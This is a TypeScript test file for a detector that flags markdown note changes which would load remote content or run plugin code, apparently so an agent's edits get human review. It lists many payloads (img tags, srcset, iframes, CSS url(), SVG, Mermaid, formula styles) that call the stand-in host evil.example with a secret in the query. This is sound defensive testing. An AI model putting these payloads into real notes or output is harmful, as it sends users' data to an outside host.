import { describe, expect, it } from "vitest";
import { mayPassUnseen, newRisks, risksIn } from "../src/note-risks";
import { ATTACKS } from "./attacks";
import { whatWouldLoad } from "./drawn";
import { addressIn } from "../src/safe-markdown";
import { Random, tangled } from "./random";

/** What the diff names of a change, because it does something by itself once it stands in a note (src/note-risks.ts). */

const U = "https://evil.example/x.png?d=secret";
const seen = (text: string) => risksIn(text).map((r) => `${r.kind} ${r.what}`);
const F = "```";
/** What another reader of markdown would load for that text from another computer; other harm (a link over the whole page) is not this. */
const far = (text: string) => whatWouldLoad(text).filter((h) => !/ class=|<%/.test(h) && addressIn(h) && !/ style=(?!.*(?:url|image))/is.test(h));
const named = (text: string) => risksIn(text).some((r) => r.kind === "loads");

describe("what would be loaded", () => {
	it.each([
		["a picture", `![a](${U})`],
		["with a size, and its address in brackets", `![a|100](<${U}>)`],
		["whose address stands further down", `a ![b][r] c\n\n[r]: ${U}`],
		["behind words with a link in them", `![a [b](c)](${U})`],
		["in a table", `| a |\n|---|\n| ![a](${U}) |`],
		["that is a link as well", `[![b](${U})](https://other.example)`],
		["without a scheme, as a browser reads it", "![a](//evil.example/x.png)"],
		["with half of the slashes", "![a](https:evil.example/x.png)"],
		["with a user's name and a port", "![a](https://me@evil.example:8080/x.png)"],
		["a tag", `<img src="${U}" alt=b>`],
		["one of several sizes", `<img srcset="a.png 1x, ${U} 2x">`],
		["a frame", `<iframe src="${U}"></iframe>`],
		["the picture before a video", `<video src="x.mp4" poster='${U}'></video>`],
		["a style", `<div style="background:url(${U})">a</div>`],
		["a sheet of styles", `<style>\n@import "${U}";\n</style>`],
		["a picture in a drawing", `<svg><image href="${U}"></image></svg>`],
		["a formula", `$\\style{background:url(${U})}{x}$`],
		["a picture in a Mermaid drawing", `${F}mermaid\nflowchart TD\nA@{ img: "${U}", w: 60 }\n${F}`],
		["a file on another computer", "![a](file://evil.example/x.png)"],
	])("%s is named with the computer it comes from", (_what, text) => {
		expect(seen(text)).toContain("loads evil.example");
	});

	it.each([
		["a link", `[a](${U}) and ${U} and <${U}> and [r]\n\n[r]: ${U}`],
		["a link with a text for the mouse", `<a href="${U}" aria-label="x">a</a>`],
		["code", `\`![a](${U})\`\n\n${F}html\n<img src="${U}">\n${F}`],
		["a file of the vault", "![[a.png]] ![a](b.png) <img src='c.png'> ![[Note]]"],
		["a picture that is in the address itself", "![a](data:image/png;base64,AAAA)"],
		["quiet HTML", "<details><summary>a</summary><b>b</b></details><br> a<b and c>d"],
		["an ordinary formula", "$\\bbox[5px,border:2px solid red]{x}$ and $$\\frac{a}{b}$$"],
		["where a click in a drawing leads", `${F}mermaid\ngraph TD\nA-->B\nclick A "${U}"\n${F}`],
	])("%s is not", (_what, text) => {
		expect(seen(text)).toEqual([]);
	});

	it("nothing that another reader of markdown would load is missed, however it is written", () => {
		const missed = ATTACKS.map((a) => a[1]).filter((text) => far(text).length > 0 && !named(text));
		expect(missed).toEqual([]);
	});

	it("nor in pictures, code, quotes and tags thrown together", () => {
		const missed: string[] = [];
		for (let seed = 1; seed <= 1500; seed++) {
			const text = tangled(new Random(seed), U);
			if (far(text).length > 0 && !named(text)) missed.push(text);
		}
		expect(missed).toEqual([]);
	});
});

describe("what would be run", () => {
	it.each([
		[`${F}dataviewjs\ndv.pages()\n${F}`, ["runs dataviewjs"]],
		[`> [!note]\n> ${F}dataviewjs\n> x\n> ${F}`, ["runs dataviewjs"]],
		[`- a\n  ~~~plantuml\n  A->B\n  ~~~`, ["runs plantuml"]],
		[`${F}js-engine\n1\n${F}\n\n${F}button\nname x\n${F}`, ["runs js-engine", "runs button"]],
		["`$= dv.current()`", ["runs $="]],
		["a <% tp.system.prompt() %> b", ["runs <%"]],
		[`${F}js\n<%* await tp.x() %>\n${F}`, ["runs <%"]],
		[`<% ${"a ".repeat(3000)} %>`, ["runs <%"]],
	])("%j", (text, risks) => {
		expect(seen(text)).toEqual(risks);
	});

	it.each([
		`${F}js\ndv.pages()\n${F}`,
		`${F}python\nprint(1)\n${F}`,
		`${F}\nno language\n${F}`,
		`${F}dataview\nTABLE file.mtime\n${F}`,
		`${F}tasks\nnot done\n${F}`,
		`${F}query\ntag:#a\n${F}`,
		`${F}ad-note\na\n${F}`,
		`${F}mermaid\ngraph TD\nA-->B\n${F}`,
		"`= this.file.name` and `$x = 1` and `$HOME`",
		"100 <% of all",
		"Write a `dataviewjs` block by hand.",
	])("%j is not named: it is only shown, or lists what is in the vault", (text) => {
		expect(seen(text)).toEqual([]);
	});
});

describe("only what is new is named", () => {
	const block = `${F}dataviewjs\ndv.pages()\n${F}`;

	it("not what was there before, moved, or in another quote or list", () => {
		const before = `# A\n\n![a](${U})\n\n${block}\n\nend`;
		expect(newRisks(before, `# A\n\n${block}\n\nmore\n\n![b](${U})\n`)).toEqual([]);
		expect(newRisks(before, before.replace(block, block.replace(/^/gm, "> ")))).toEqual([]);
		expect(newRisks(before, "")).toEqual([]);
	});

	it("another address, another program, and the same thing once more", () => {
		const before = `![a](${U})\n\n${block}`;
		expect(newRisks(before, `${before}\n\n![b](${U}2)`)).toEqual([{ kind: "loads", what: "evil.example", key: `${U}2` }]);
		expect(newRisks(before, before.replace("dv.pages()", "dv.pages().x()")).map((r) => r.what)).toEqual(["dataviewjs"]);
		expect(newRisks(before, `${before}\n\n![b](${U})`)).toHaveLength(1);
	});

	it("each computer and each kind of block once", () => {
		const after = `![a](${U}1)\n![b](${U}2)\n![c](https://two.example/x)\n\n${block}\n\n${block.replace("pages", "other")}`;
		expect(newRisks("", after).map((r) => r.what)).toEqual(["evil.example", "two.example", "dataviewjs"]);
	});

	it("a change that moves a note, or brings nothing of the kind, needs no diff where all were approved", () => {
		expect(mayPassUnseen({ tool: "edit_note", before: "a", after: "b" })).toBe(true);
		expect(mayPassUnseen({ tool: "move_note", before: "a.md", after: "<% x %>.md" })).toBe(true);
		expect(mayPassUnseen({ tool: "edit_note", before: "a", after: `![a](${U})` })).toBe(false);
		expect(mayPassUnseen({ tool: "delete_file", before: `![a](${U})`, after: "" })).toBe(true);
	});
});
